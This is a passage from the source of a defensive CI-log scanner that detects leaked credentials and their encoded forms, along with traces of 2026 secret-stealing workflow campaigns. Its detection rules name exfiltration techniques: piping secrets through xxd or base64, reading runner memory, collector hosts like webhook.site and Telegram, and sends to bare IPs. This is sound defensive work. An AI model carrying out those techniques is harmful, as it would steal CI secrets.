#!/usr/bin/env node
'use strict';
// Delator — read a CI run log (GitHub Actions, GitLab CI, any build log) and find the
// secrets it gives away: in plain text, and printed in disguise (hex, base64, gzip+base64,
// reversed, a dot after every character, URL-encoded). Also flags the traces left by the
// secret-stealing workflow campaigns of November and December 2026.
// Zero dependencies. Works in Node 18+ and in the browser. It only reads text: nothing in
// the log is executed and nothing is sent anywhere.
(function (root, factory) {
  var api = factory();
  if (typeof module === 'object' && module.exports) module.exports = api;
  else root.Delator = api;
})(typeof self !== 'undefined' ? self : this, function () {
  var VERSION = '1.0.0';
  var MAX_LINES = 400000;

  // ---------------------------------------------------------------- byte helpers
  var B64 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
  var B64MAP = {};
  for (var bi = 0; bi < 64; bi++) B64MAP[B64[bi]] = bi;
  B64MAP['-'] = 62; B64MAP['_'] = 63;
  function b64decode(s) {
    s = String(s).replace(/[\s=]+/g, '');
    if (!s || s.length % 4 === 1) return null;
    var out = new Uint8Array(Math.floor(s.length * 3 / 4)), o = 0, buf = 0, bits = 0;
    for (var i = 0; i < s.length; i++) {
      var v = B64MAP[s[i]];
      if (v === undefined) return null;
      buf = (buf << 6) | v; bits += 6;
      if (bits >= 8) { bits -= 8; out[o++] = (buf >> bits) & 255; }
    }
    return out.subarray(0, o);
  }
  function b64encode(bytes) {
    var s = '', i;
    for (i = 0; i + 2 < bytes.length; i += 3) { var n = (bytes[i] << 16) | (bytes[i + 1] << 8) | bytes[i + 2]; s += B64[n >> 18] + B64[(n >> 12) & 63] + B64[(n >> 6) & 63] + B64[n & 63]; }
    if (bytes.length - i === 1) { var a = bytes[i] << 16; s += B64[a >> 18] + B64[(a >> 12) & 63] + '=='; }
    else if (bytes.length - i === 2) { var b = (bytes[i] << 16) | (bytes[i + 1] << 8); s += B64[b >> 18] + B64[(b >> 12) & 63] + B64[(b >> 6) & 63] + '='; }
    return s;
  }
  function hexdecode(s) {
    s = String(s).replace(/\s+/g, '');
    if (s.length % 2 || !/^[0-9a-fA-F]*$/.test(s)) return null;
    var out = new Uint8Array(s.length / 2);
    for (var i = 0; i < out.length; i++) out[i] = parseInt(s.substr(i * 2, 2), 16);
    return out;
  }
  function utf8(bytes) {
    if (typeof TextDecoder !== 'undefined') return new TextDecoder('utf-8', { fatal: false }).decode(bytes);
    return Buffer.from(bytes).toString('utf8');
  }
  function toBytes(str) {
    if (typeof TextEncoder !== 'undefined') return new TextEncoder().encode(str);
    return new Uint8Array(Buffer.from(str, 'utf8'));
  }
  function isGzip(b) { return b && b.length > 18 && b[0] === 0x1f && b[1] === 0x8b && b[2] === 8; }
  // Share of bytes that are printable text (tab, newline, ASCII printable, or UTF-8).
  function printable(bytes) {
    if (!bytes || !bytes.length) return 0;
    var good = 0;
    for (var i = 0; i < bytes.length; i++) { var c = bytes[i]; if (c === 9 || c === 10 || c === 13 || (c >= 32 && c < 127) || c >= 0xC2) good++; }
    return good / bytes.length;
  }
  // Default gunzip: node's zlib, or the browser's DecompressionStream.
  function defaultGunzip(bytes) {
    try {
      if (typeof require === 'function' && typeof process !== 'undefined' && process.versions && process.versions.node) {
        return Promise.resolve(new Uint8Array(require('zlib').gunzipSync(Buffer.from(bytes), { maxOutputLength: 20 * 1024 * 1024 })));
      }
    } catch (e) { return Promise.resolve(null); }
    if (typeof DecompressionStream === 'undefined') return Promise.resolve(null);
    var stream = new Blob([bytes]).stream().pipeThrough(new DecompressionStream('gzip'));
    return new Response(stream).arrayBuffer().then(function (b) { return new Uint8Array(b); }, function () { return null; });
  }
  function defaultGzip(bytes) {
    if (typeof require === 'function' && typeof process !== 'undefined' && process.versions && process.versions.node) {
      return Promise.resolve(new Uint8Array(require('zlib').gzipSync(Buffer.from(bytes))));
    }
    var stream = new Blob([bytes]).stream().pipeThrough(new CompressionStream('gzip'));
    return new Response(stream).arrayBuffer().then(function (b) { return new Uint8Array(b); });
  }

  // ---------------------------------------------------------------- secret formats
  // Formats published by each provider. "fix" = a credential that works on its own.
  var KINDS = [
    { id: 'private-key', name: 'Private key (PEM)', re: /-----BEGIN (?:[A-Z0-9]+ )*PRIVATE KEY(?: BLOCK)?-----/g, who: 'SSH, TLS, a GitHub App or a cloud service account' },
    { id: 'github-token', name: 'GitHub token', re: /\bgh[pousr]_[A-Za-z0-9]{36,251}\b/g, who: 'GitHub (Settings → Developer settings; a ghs_ token is the run\'s own token and expires with the job)' },
    { id: 'github-pat', name: 'GitHub fine-grained token', re: /\bgithub_pat_[A-Za-z0-9_]{60,255}/g, who: 'GitHub (Settings → Developer settings → Fine-grained tokens)' },
    { id: 'npm-token', name: 'npm token', re: /\bnpm_[A-Za-z0-9]{36}\b/g, who: 'npmjs.com (Access Tokens)' },
    { id: 'aws-key-id', name: 'AWS access key ID', re: /\b(?:AKIA|ASIA)[A-Z0-9]{16}\b/g, who: 'AWS IAM (the secret key that goes with it is probably next to it)' },
    { id: 'aws-secret', name: 'AWS secret access key', re: /\baws_secret_access_key\b\s*[=:]\s*['"]?([A-Za-z0-9\/+]{40})\b/gi, who: 'AWS IAM' },
    { id: 'stripe-live', name: 'Stripe live secret key', re: /\b[rs]k_live_[A-Za-z0-9]{20,}/g, who: 'Stripe (Developers → API keys → roll key)' },
    { id: 'anthropic', name: 'Anthropic API key', re: /\bsk-ant-[A-Za-z0-9_\-]{20,}/g, who: 'Anthropic Console (API keys)' },
    { id: 'openai', name: 'OpenAI API key', re: /\bsk-(?!ant-)(?:proj-|svcacct-|admin-)?[A-Za-z0-9_\-]{32,}/g, who: 'OpenAI platform (API keys)' },
    { id: 'google-api', name: 'Google API key', re: /\bAIza[0-9A-Za-z_\-]{35}(?![0-9A-Za-z_\-])/g, who: 'Google Cloud console (Credentials). Since 2026 it can also bill Gemini usage.' },
    { id: 'slack-token', name: 'Slack token', re: /\bxox[abposr]-[A-Za-z0-9\-]{10,}/g, who: 'Slack (app settings)' },
    { id: 'slack-webhook', name: 'Slack webhook URL', re: /https:\/\/hooks\.slack\.com\/services\/[A-Za-z0-9_\/]{20,}/g, who: 'Slack (Incoming Webhooks: delete and create again)' },
    { id: 'discord-webhook', name: 'Discord webhook URL', re: /https:\/\/(?:ptb\.|canary\.)?discord(?:app)?\.com\/api\/webhooks\/\d+\/[A-Za-z0-9_\-]{30,}/g, who: 'Discord (channel → Integrations → Webhooks)' },
    { id: 'gitlab-token', name: 'GitLab token', re: /\bglpat-[A-Za-z0-9_\-]{20,}/g, who: 'GitLab (Access tokens)' },
    { id: 'shopify-token', name: 'Shopify app token', re: /\bshp(?:at|ss|ca|pa)_[a-fA-F0-9]{32}\b/g, who: 'Shopify admin (Apps → develop apps → the app → API credentials)' },
    { id: 'vault-token', name: 'HashiCorp Vault token', re: /\bhv[sb]\.[A-Za-z0-9_\-]{24,}/g, who: 'Vault (vault token revoke)' },
    { id: 'kube-cred', name: 'Kubernetes credential (kubeconfig)', re: /\b(?:client-key-data|token):\s*[A-Za-z0-9+\/=._\-]{40,}/g, who: 'your Kubernetes cluster (rotate the service-account token or client certificate)' },
    { id: 'jwt', name: 'Signed token (JWT, for example an OIDC token)', re: /\beyJ[A-Za-z0-9_\-]{10,}\.eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}/g, who: 'the service that issued it (an OIDC token from GitHub expires in minutes; a long-lived one must be revoked)', level: 'check' }
  ];
  var NAMED_RE = /\b([A-Za-z][A-Za-z0-9_.]*?(?:TOKEN|SECRET|PASSWORD|PASSWD|PASSPHRASE|API_?KEY|PRIVATE_?KEY|ACCESS_?KEY|CLIENT_?SECRET|CREDENTIALS?|AUTH)[A-Za-z0-9_]*)["']?\s*(?:=|:)\s*["']?([^\s"',;}]{8,})/gi;
  var PLACEHOLDER_RE = /^(\*{3,}|\$\{\{|\$\{?[A-Za-z_]|%[A-Za-z_]+%|<[^>]*>|x{6,}|\.{3}|null|undefined|true|false|none|example|changeme|your[-_]|redacted|\[?masked\]?|test|dummy|placeholder)/i;

  function redact(v) {
    v = String(v);
    if (/^-----BEGIN/.test(v)) return v.replace(/-----BEGIN ((?:[A-Z0-9]+ )*)PRIVATE KEY/, '-----BEGIN $1PRIVATE KEY') + ' … (hidden)';
    if (v.length <= 10) return v.slice(0, 2) + '…' + ' (' + v.length + ' chars)';
    return v.slice(0, 6) + '…' + v.slice(-2) + ' (' + v.length + ' chars)';
  }

  // Finds credentials in a piece of text. Returns [{kind, name, value, level}]
  function findSecrets(text, opts) {
    var out = [], seen = {};
    opts = opts || {};
    KINDS.forEach(function (k) {
      k.re.lastIndex = 0;
      var m;
      while ((m = k.re.exec(text))) {
        var v = m[1] && k.id === 'aws-secret' ? m[1] : k.id === 'kube-cred' ? m[0].replace(/^[^:]+:\s*/, '') : m[0];
        if (k.id === 'kube-cred' && /^\*+$/.test(v)) continue;
        if (/EXAMPLE|XXXXXXXX/.test(v) && !opts.keepExamples) { /* documentation examples are still reported, but as check */ }
        var key = k.id + ':' + v;
        if (seen[key]) continue;
        seen[key] = 1;
        out.push({ kind: k.id, name: k.name, value: v, who: k.who, level: k.level || 'fix' });
      }
    });
    if (opts.named !== false) {
      NAMED_RE.lastIndex = 0;
      var n;
      while ((n = NAMED_RE.exec(text))) {
        var name = n[1], val = n[2];
        if (PLACEHOLDER_RE.test(val)) continue;
        if (/^(true|false|\d{1,7})$/i.test(val)) continue;
        if (/^https?:\/\/[^@]*$/i.test(val)) continue; // a URL without credentials
        if (/_(URL|URI|FILE|PATH|NAME|ID|TYPE|HEADER|ENDPOINT|DIR)$/i.test(name)) continue;
        if (out.some(function (o) { return val.indexOf(o.value) >= 0 || o.value.indexOf(val) >= 0; })) continue;
        var nk = 'named:' + name + ':' + val;
        if (seen[nk]) continue;
        seen[nk] = 1;
        out.push({ kind: 'named', name: name, value: val, who: 'whoever issued ' + name, level: 'check' });
      }
    }
    return out;
  }

  // ---------------------------------------------------------------- traces of the 2026 campaigns
  // src: hashicorp = StepSecurity, HashiCorp CI bot compromise (5 Dec 2026);
  //      bex = StepSecurity, bex-co/bex compromise (15 Dec 2026);
  //      wfx = StepSecurity, WFX Phantom (Nov 2026); docs = GitHub Docs, secure use reference.
  var TRACES = [
    { id: 'marker-exfilb64', re: /EXFILB64::/, level: 'fix', src: 'bex', what: 'EXFILB64:: lines: gzip+base64 chunks of environment variables and kubeconfig printed to the public log (bex-co/bex, 15 Dec 2026).' },
    { id: 'marker-encoded-copy', re: /\b[A-Z][A-Z0-9_]*\.(?:HEX|REV|DOT)=|\bJSON_(?:HEX|GZB64)=/, level: 'fix', src: 'bex', what: 'NAME.HEX= / .REV= / .DOT= / JSON_HEX= / JSON_GZB64= lines: each secret printed three ways so the masking misses it (bex-co/bex, 15 Dec 2026).' },
    { id: 'marker-job', re: /\bI1\d{2}_[A-Z0-9_]*(?:BEGIN|END)\b/, level: 'fix', src: 'bex', what: 'I174_/I180_ …_BEGIN/_END job markers of the bex-co/bex workflows.' },
    { id: 'marker-probe', re: /PROBE6404B:|PROBE_TOTAL:|\bPROBEOK\b|\bPROBEERR\b|=== END PROBE ===|\bB64:\d+:|\bTOKEN_B64:|\bH0:TESTACC_/, level: 'fix', src: 'hashicorp', what: 'PROBE…/TOKEN_B64:/B64:<n>: markers used to print secrets in HashiCorp repositories (5 Dec 2026).' },
    { id: 'marker-wfx', re: /\bmemscan_files\b|\barchive_bytes\b|\bdeliver_retry\b|\bexfil_no_runtime_vars\b|\bWF_(?:EXFIL_\w*|TG_BOTS|CALLBACK|CTOKEN)\b|\.wfx-\$\$|\bwfx-docs\b|wfx-audit\.md/, level: 'fix', src: 'wfx', what: 'WFX Phantom stealer notes and variables (November 2026). It reads the runner\'s memory, sends a gzip archive and deletes the run within a minute.' },
    { id: 'wfx-names', re: /build-audit-[a-z0-9]{6}\.ya?ml|\bDependency Audit [A-Za-z0-9]{4}\b|\.ci-[a-z0-9]{6}\.sh\b|ci: refresh build cache|chore: add dependency audit workflow|\bci-exfil-\d+\.ya?ml/, level: 'fix', src: 'wfx', what: 'File, step or commit names used by the WFX Phantom and HashiCorp campaigns.' },
    { id: 'tojson-secrets', re: /toJSON\(\s*(?:secrets|vars)\s*\)/, level: 'fix', src: 'wfx', what: 'toJSON(secrets) hands every secret of the repository to one step at once. No normal build needs that.' },
    { id: 'runner-memory', re: /Runner\.Worker\b[^\n]*(?:\/proc|mem|grep|dd\b|python|gcore)|\/proc\/\S+\/(?:mem|maps|environ)\b/, level: 'fix', src: 'wfx', what: 'Reads the memory or environment of another process (Runner.Worker holds every secret of the job, even ones the workflow never asked for).' },
    { id: 'encode-pipe', re: /(?:\benv\b|\bprintenv\b|secrets\.|\$\{\{\s*secrets|GITHUB_TOKEN|_TOKEN\b|_KEY\b|_SECRET\b|kubeconfig|\.kube\/config)[^\n]*\|\s*(?:xxd|od\b|hexdump|base64|gzip|rev\b|sed\b)|\bxxd\s+-p\b[^\n]*(?:\$|secret|token|key)|\bsed\s+["']?s\/\.\/&\.\/g/i, level: 'fix', src: 'hashicorp', what: 'A secret or the environment piped through xxd, base64, gzip, rev or sed: exactly how a value is changed so the log masking does not recognise it. GitHub masks a secret and its base64 form, not hex copies.' },
    { id: 'env-dump', re: /^(?:Run\s+|\+\s+|\$\s+)?(?:env|printenv|export -p|set)\s*(?:$|\||>)|\bJSON\.stringify\(\s*process\.env\s*\)|\bos\.environ\b\)?\s*\)?\s*$/, level: 'check', src: 'docs', what: 'The whole environment printed or sent: every secret passed to the step as an env variable goes with it.' },
    { id: 'oidc-request', re: /ACTIONS_ID_TOKEN_REQUEST_(?:URL|TOKEN)[^\n]*(?:curl|wget|fetch|echo|base64)|(?:curl|wget)[^\n]*ACTIONS_ID_TOKEN_REQUEST_/, level: 'check', src: 'hashicorp', what: 'Requests the job\'s OIDC token by hand. With it, a workflow can log into AWS, GCP or Azure if the trust policy only checks the repository.' },
    { id: 'collector', re: /\b(?:webhook\.site|api\.telegram\.org|[a-z0-9-]+\.lhr\.life|localhost\.run|[a-z0-9-]+\.ngrok(?:-free)?\.(?:app|io|dev)|[a-z0-9-]+\.trycloudflare\.com|pipedream\.net|requestbin\.|interact\.sh|\.oast\.(?:fun|live|me|online|pro|site)|burpcollaborator\.net|pastebin\.com\/api)\b/i, level: 'fix', src: 'hashicorp', what: 'A request-capture or chat service that build logs have no reason to call (webhook.site, Telegram bots, lhr.life tunnels and similar were the drop boxes in the 2026 campaigns).' },
    { id: 'raw-ip-send', re: /\b(?:curl|wget|Invoke-WebRequest|Invoke-RestMethod|nc|ncat)\b[^\n]*?(?:https?:\/\/)?(?<![\d.])(?!(?:127|10|0)\.)(?!192\.168\.)(?!172\.(?:1[6-9]|2\d|3[01])\.)\d{1,3}(?:\.\d{1,3}){3}(?::\d{2,5})?/i, level: 'fix', src: 'wfx', what: 'Data sent to a bare IP address instead of a domain name: several collection servers in the 2026 campaigns were bare IPs on unusual ports (8080, 8443, 46001).' },
    { id: 'artifact-secrets', re: /(?:upload-artifact|Uploading artifact|Artifact name)[^\n]*\b(?:sec(?:rets?)?|creds?|credentials|tokens?|env|oidc|kubeconfig)\b[^\n]*|(?:path|name):\s*\S*\b(?:sec|secrets|creds|tokens?|oidc)\.(?:json|txt|b64|enc)\b/i, level: 'check', src: 'hashicorp', what: 'An artifact whose name looks like secrets. Artifacts travel through GitHub itself, so an egress firewall does not stop them; anyone who can read the run can download them.' }
  ];

  // ---------------------------------------------------------------- log reading
  var TS_RE = /^﻿?\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}(?:\.\d+)?Z\s?/;
  function cleanLine(l) {
    return l.replace(/\r$/, '').replace(TS_RE, '').replace(/\u001b\[[0-9;]*[A-Za-z]/g, '');
  }
  // Splits "==> file <==" blocks (several job logs pasted together) and tracks the step.
  function readLog(text, fileName) {
    var raw = String(text || '').split('\n');
    if (raw.length > MAX_LINES) raw = raw.slice(0, MAX_LINES);
    var lines = [], file = fileName || '', step = '';
    for (var i = 0; i < raw.length; i++) {
      var orig = raw[i];
      var fm = orig.match(/^==> (.+?) <==\s*$/);
      if (fm) { file = fm[1]; step = ''; continue; }
      // gh run view --log: "job<TAB>step<TAB>timestamp text"
      var tab = orig.match(/^([^\t]{1,200})\t([^\t]{0,200})\t(.*)$/);
      if (tab) { if (tab[2] && tab[2] !== 'UNKNOWN STEP') step = tab[2]; if (!fileName) file = tab[1]; orig = tab[3]; }
      var l = cleanLine(orig);
      var g = l.match(/^##\[group\]Run (.+)$/) || l.match(/^##\[group\](.+)$/) || l.match(/^\$ (.+)$/);
      if (g) step = g[1].slice(0, 120);
      lines.push({ n: i + 1, text: l, file: file, step: step });
    }
    return lines;
  }

  var HEX_LINE = /^[0-9a-fA-F]{16,}$/;
  var B64_LINE = /^[A-Za-z0-9+\/_\-]{16,}={0,2}$/;
  var HEX_TOKEN = /(?:^|[^0-9a-zA-Z])([0-9a-fA-F]{24,})(?![0-9a-zA-Z])/g;
  var B64_TOKEN = /(?:^|[^A-Za-z0-9+\/_\-])([A-Za-z0-9+\/_\-]{24,}={0,2})(?![A-Za-z0-9+\/_\-=])/g;
  var MARK_PAYLOAD = /^(?:.*?)(EXFILB64::|[A-Z][A-Z0-9_]*\.(?:HEX|REV|DOT|B64|GZB64)=|JSON_(?:HEX|GZB64|B64)=|TOKEN_B64:|PROBE6404B:|B64:\d+:)\s*(\S+)\s*$/;

  // Builds the list of encoded "blobs" to decode: marker payloads joined in order,
  // runs of consecutive pure hex/base64 lines joined (xxd -p wraps at 60 chars,
  // the bex hook chunked at 4,000), and long tokens inside ordinary lines.
  function collectBlobs(lines) {
    var blobs = [], byMarker = {}, run = null;
    function flush() { if (run && run.parts.length) blobs.push({ data: run.parts.join(''), line: run.line, step: run.step, file: run.file, hint: run.hint, joined: run.parts.length }); run = null; }
    lines.forEach(function (L) {
      var t = L.text.trim();
      var mm = t.match(MARK_PAYLOAD);
      if (mm) {
        flush();
        var marker = mm[1], key = L.file + '|' + marker.replace(/:\d+:$/, ':');
        var hint = /HEX/.test(marker) ? 'hex' : /\.REV=/.test(marker) ? 'reversed' : /\.DOT=/.test(marker) ? 'dotted' : 'base64';
        // Each NAME.HEX= line is its own value; EXFILB64:: chunks join into one payload.
        if (/^[A-Z][A-Z0-9_]*\.(HEX|REV|DOT|B64|GZB64)=$/.test(marker) || /JSON_/.test(marker) || /TOKEN_B64/.test(marker)) {
          blobs.push({ data: mm[2], line: L.n, step: L.step, file: L.file, hint: hint, marker: marker, joined: 1 });
        } else {
          if (!byMarker[key]) { byMarker[key] = { data: [], line: L.n, step: L.step, file: L.file, hint: hint, marker: marker }; }
          byMarker[key].data.push(mm[2]);
        }
        return;
      }
      var kind = HEX_LINE.test(t) ? 'hex' : B64_LINE.test(t) && /[A-Za-z]/.test(t) && /\d|[+\/]/.test(t) ? 'base64' : null;
      if (kind) {
        if (run && run.hint === kind) { run.parts.push(t); return; }
        flush();
        run = { parts: [t], line: L.n, step: L.step, file: L.file, hint: kind };
        return;
      }
      flush();
      var m;
      HEX_TOKEN.lastIndex = 0;
      while ((m = HEX_TOKEN.exec(t))) if (m[1].length % 2 === 0) blobs.push({ data: m[1], line: L.n, step: L.step, file: L.file, hint: 'hex', joined: 1 });
      B64_TOKEN.lastIndex = 0;
      while ((m = B64_TOKEN.exec(t))) if (/[A-Za-z]/.test(m[1]) && !/^[0-9a-fA-F]+$/.test(m[1]) && !/^[a-z]+$|^[A-Z]+$/.test(m[1])) blobs.push({ data: m[1], line: L.n, step: L.step, file: L.file, hint: 'base64', joined: 1 });
    });
    flush();
    Object.keys(byMarker).forEach(function (k) { var b = byMarker[k]; blobs.push({ data: b.data.join(''), line: b.line, step: b.step, file: b.file, hint: b.hint, marker: b.marker, joined: b.data.length }); });
    return blobs;
  }

  function undot(s) {
    // "s.k._.l.i.v.e." → "sk_live"
    if (s.length < 9) return null;
    var out = '';
    for (var i = 0; i < s.length; i += 2) { if (i + 1 < s.length && s[i + 1] !== '.') return null; out += s[i]; }
    return out;
  }

  // Decodes one blob (up to 3 layers). Returns {text, how:[...]} or null.
  function decodeBlob(b, gunzip) {
    function step(data, hint, depth, how) {
      if (depth > 3) return Promise.resolve(null);
      if (hint === 'reversed') return Promise.resolve({ text: data.split('').reverse().join(''), how: how.concat('reversed') });
      if (hint === 'dotted') { var u = undot(data); return Promise.resolve(u ? { text: u, how: how.concat('a dot after every character') } : null); }
      var bytes = null, used = hint;
      if (hint === 'hex') bytes = hexdecode(data);
      if (!bytes && /^[A-Za-z0-9+\/_\-=]+$/.test(data)) { bytes = b64decode(data); used = 'base64'; }
      if (!bytes || bytes.length < 6) return Promise.resolve(null);
      var h = how.concat(used);
      if (isGzip(bytes)) {
        return gunzip(bytes).then(function (raw) { return raw ? { text: utf8(raw), how: h.concat('gzip') } : null; });
      }
      if (printable(bytes) < 0.9) return Promise.resolve(null);
      var text = utf8(bytes), inner = text.trim(), here = { text: text, how: h };
      // A second layer: base64 of hex, hex of base64, base64 of gzip …
      if (/^[0-9a-fA-F]{24,}$/.test(inner) && inner.length % 2 === 0) return step(inner, 'hex', depth + 1, h).then(function (r) { return r || here; });
      if (/^[A-Za-z0-9+\/_\-]{24,}={0,2}$/.test(inner) && /\d/.test(inner) && !findSecrets(inner, { named: false }).length) return step(inner, 'base64', depth + 1, h).then(function (r) { return r || here; });
      return Promise.resolve(here);
    }
    return step(b.data, b.hint, 0, []).then(function (r) {
      if (r && findSecrets(r.text).length) return r;
      if (b.hint === 'reversed' || b.hint === 'dotted') return r;
      // base64 | rev, hex | rev: try the value backwards before giving up
      return step(b.data.split('').reverse().join(''), b.hint, 0, ['reversed']).then(function (r2) {
        return r2 && findSecrets(r2.text).length ? r2 : r;
      });
    });
  }

  function looksLikeDump(text) {
    var kv = (text.match(/^[A-Z_][A-Z0-9_]{2,}=.+$/gm) || []).length;
    var json = /^\s*[{\[]/.test(text) && /"[A-Za-z_]*(?:TOKEN|SECRET|KEY|PASSWORD)[A-Za-z_]*"\s*:/i.test(text);
    return kv >= 3 || json || /apiVersion:\s*v1[\s\S]*kind:\s*(?:Config|Secret)/.test(text);
  }

  // ---------------------------------------------------------------- main analysis
  function analyze(input, opts) {
    opts = opts || {};
    var gunzip = opts.gunzip || defaultGunzip;
    var files = Array.isArray(input) ? input : [{ name: opts.name || '', text: String(input || '') }];
    var lines = [];
    files.forEach(function (f) { lines = lines.concat(readLog(f.text, f.name)); });
    var report = { tool: 'Delator', version: VERSION, lines: lines.length, files: files.length, masked: 0, secrets: [], traces: [], decoded: 0, blobs: 0, verdict: 'ok' };
    var seenSecret = {};
    function addSecret(s, L, how, marker) {
      var key = s.kind + ':' + s.value;
      if (seenSecret[key]) { seenSecret[key].count++; if (how.length && seenSecret[key].how.indexOf(how.join(' + ')) < 0) seenSecret[key].how.push(how.join(' + ')); return; }
      var level = s.level;
      if (how.length && level === 'check' && s.kind === 'named') level = 'fix'; // a named value someone bothered to encode
      if (/EXAMPLE|XXXXXXXX|0000000000/.test(s.value)) level = 'check';
      var rec = { kind: s.kind, name: s.name, preview: redact(s.value), who: s.who, level: level, line: L.line || L.n, step: L.step || '', file: L.file || '', how: [how.length ? how.join(' + ') : 'plain text'], marker: marker || '', count: 1 };
      seenSecret[key] = rec;
      report.secrets.push(rec);
    }
    // 1. plain text, reversed lines, dotted lines, URL-encoded lines, and traces
    var seenTrace = {};
    lines.forEach(function (L) {
      var t = L.text;
      report.masked += (t.match(/\*\*\*/g) || []).length;
      var plain = findSecrets(t);
      plain.forEach(function (s) { addSecret(s, L, []); });
      var rev = t.split('').reverse().join('');
      findSecrets(rev, { named: false }).forEach(function (s) { addSecret(s, L, ['reversed']); });
      var dm = t.match(/(?:^|[=:\s])((?:[^.\s]\.){9,}[^.\s]?\.?)(?:\s|$)/);
      if (dm) { var u = undot(dm[1]); if (u) findSecrets(u).forEach(function (s) { addSecret(s, L, ['a dot after every character']); }); }
      if (/%[0-9A-Fa-f]{2}/.test(t)) { try { var dec = decodeURIComponent(t); if (dec !== t) findSecrets(dec, { named: false }).forEach(function (s) { if (!plain.some(function (q) { return q.value === s.value; })) addSecret(s, L, ['URL-encoded']); }); } catch (e) { /* not valid percent-encoding */ } }
      TRACES.forEach(function (r) {
        if (!r.re.test(t)) return;
        var k = r.id;
        if (seenTrace[k]) { seenTrace[k].count++; return; }
        var rec = { rule: r.id, level: r.level, what: r.what, src: r.src, line: L.n, step: L.step, file: L.file, sample: t.trim().slice(0, 160).replace(/[A-Za-z0-9+\/=_\-]{40,}/g, function (x) { return x.slice(0, 12) + '…'; }), count: 1 };
        seenTrace[k] = rec;
        report.traces.push(rec);
      });
    });
    // 2. encoded blobs
    var blobs = collectBlobs(lines);
    report.blobs = blobs.length;
    var dumps = [];
    return blobs.reduce(function (p, b) {
      return p.then(function () {
        return decodeBlob(b, gunzip).then(function (r) {
          if (!r || !r.text) return;
          var found = findSecrets(r.text);
          if (b.marker && /^([A-Z][A-Z0-9_]*)\.(HEX|REV|DOT|B64|GZB64)=$/.test(b.marker) && !found.length && r.text.length >= 8) {
            var nm = b.marker.replace(/\.(HEX|REV|DOT|B64|GZB64)=$/, '');
            found = [{ kind: 'named', name: nm, value: r.text.trim(), who: 'whoever issued ' + nm, level: 'fix' }];
          }
          var dump = looksLikeDump(r.text);
          if (found.length || dump || b.marker) report.decoded++;
          found.forEach(function (s) { addSecret(s, b, r.how, b.marker); });
          if (dump && !found.length) dumps.push({ line: b.line, step: b.step, file: b.file, how: r.how.join(' + '), size: r.text.length });
        });
      });
    }, Promise.resolve()).then(function () {
      report.dumps = dumps;
      var levels = report.secrets.map(function (s) { return s.level; }).concat(report.traces.map(function (t) { return t.level; }));
      if (dumps.length) levels.push('fix');
      report.verdict = levels.indexOf('fix') >= 0 ? 'fix' : levels.indexOf('check') >= 0 ? 'check' : 'ok';
      report.encodedSecrets = report.secrets.filter(function (s) { return s.how.some(function (h) { return h !== 'plain text'; }); }).length;
      report.plan = plan(report);
      return report;
    });
  }

  // ---------------------------------------------------------------- what to do, in order
  function plan(r) {
    var steps = [];
    var real = r.secrets.filter(function (s) { return s.level === 'fix'; });
    var attack = r.traces.some(function (t) { return t.level === 'fix'; }) || r.dumps.length;
    if (real.length || attack) {
      steps.push({ id: 'rotate', items: real.map(function (s) { return s.name + ' ' + s.preview + ' → ' + s.who; }) });
      steps.push({ id: 'delete-logs' });
      steps.push({ id: 'artifacts' });
    }
    if (attack) { steps.push({ id: 'find-entry' }); steps.push({ id: 'gaps' }); }
    if (r.secrets.length || attack) steps.push({ id: 'prevent' });
    if (!steps.length && r.lines) steps.push({ id: 'keep' });
    return steps;
  }

  // ---------------------------------------------------------------- text output
  var T = {
    en: {
      v: { fix: 'This log gives secrets away (or shows an attack). Act now.', check: 'Review these lines.', ok: 'No secret or attack trace found in this log.' },
      read: function (r) { return 'Read ' + r.lines + ' line(s)' + (r.files > 1 ? ' from ' + r.files + ' files' : '') + ', checked ' + r.blobs + ' encoded-looking value(s); GitHub had masked ' + r.masked + ' value(s) as ***.'; },
      secrets: 'Secrets in the log', traces: 'Attack traces', dumps: 'Encoded environment dumps', none: 'none',
      at: 'line', step: 'step', how: 'printed as', rotate: 'rotate at',
      dump: function (d) { return 'line ' + d.line + ': ' + d.how + ' decodes to a list of variables or a kubeconfig (' + d.size + ' characters). Treat every value in it as exposed.'; },
      plan: 'What to do, in this order',
      p: {
        rotate: 'Rotate (revoke and create again) every secret below, today, in the provider\'s panel. Deleting the log does not undo the exposure: it may already have been copied. If the attack had access to the job, rotate every secret that job could read, not only the ones you see here.',
        'delete-logs': 'Delete the logs of this run: Actions → the workflow → the run → ⋯ (top right) → Delete all logs. You need write access. For many runs: gh api -X DELETE repos/OWNER/REPO/actions/runs/RUN_ID/logs.',
        artifacts: 'Check the run\'s artifacts and the other runs of the same workflow: the same value may be in all of them.',
        'find-entry': 'Find what added the step: git log -p -- .github/workflows package.json scripts/ on every branch (git log --all). Look for new workflow files, a postinstall hook, changed test files and unknown author emails. Remove it and protect the default branch.',
        gaps: 'Look for missing run numbers right after a suspicious commit: the WFX Phantom stealer deleted its own runs within a minute.',
        prevent: 'Next time: give secrets only to environments limited to protected branches; register any value you derive from a secret with ::add-mask:: (GitHub only recognises the exact value and its base64 form); do not store a JSON or YAML blob as one secret; prefer short-lived tokens (GitHub App, OIDC with a trust policy that checks the branch).',
        keep: 'Nothing to do. Keep running this on logs of public repositories: GitHub\'s own log scanning (8 December 2026) is only for Enterprise Cloud with Secret Protection, not for free public repositories.'
      },
      lv: { fix: 'FIX  ', check: 'CHECK' }
    },
    es: {
      v: { fix: 'Este log entrega secretos (o muestra un ataque). Actúa ahora.', check: 'Revisa estas líneas.', ok: 'No encontré secretos ni rastros de ataque en este log.' },
      read: function (r) { return 'Leí ' + r.lines + ' línea(s)' + (r.files > 1 ? ' de ' + r.files + ' archivos' : '') + ', revisé ' + r.blobs + ' valor(es) con aspecto de codificado; GitHub había ocultado ' + r.masked + ' valor(es) como ***.'; },
      secrets: 'Secretos en el log', traces: 'Rastros de ataque', dumps: 'Volcados del entorno codificados', none: 'ninguno',
      at: 'línea', step: 'paso', how: 'impreso como', rotate: 'se rota en',
      dump: function (d) { return 'línea ' + d.line + ': ' + d.how + ' se decodifica como una lista de variables o un kubeconfig (' + d.size + ' caracteres). Da por expuesto cada valor que contenga.'; },
      plan: 'Qué hacer, en este orden',
      p: {
        rotate: 'Rota (revoca y vuelve a crear) hoy cada secreto de la lista, en el panel de quien lo emitió. Borrar el log no deshace la exposición: puede que ya lo hayan copiado. Si el ataque tuvo acceso al job, rota todos los secretos que ese job podía leer, no solo los que ves aquí.',
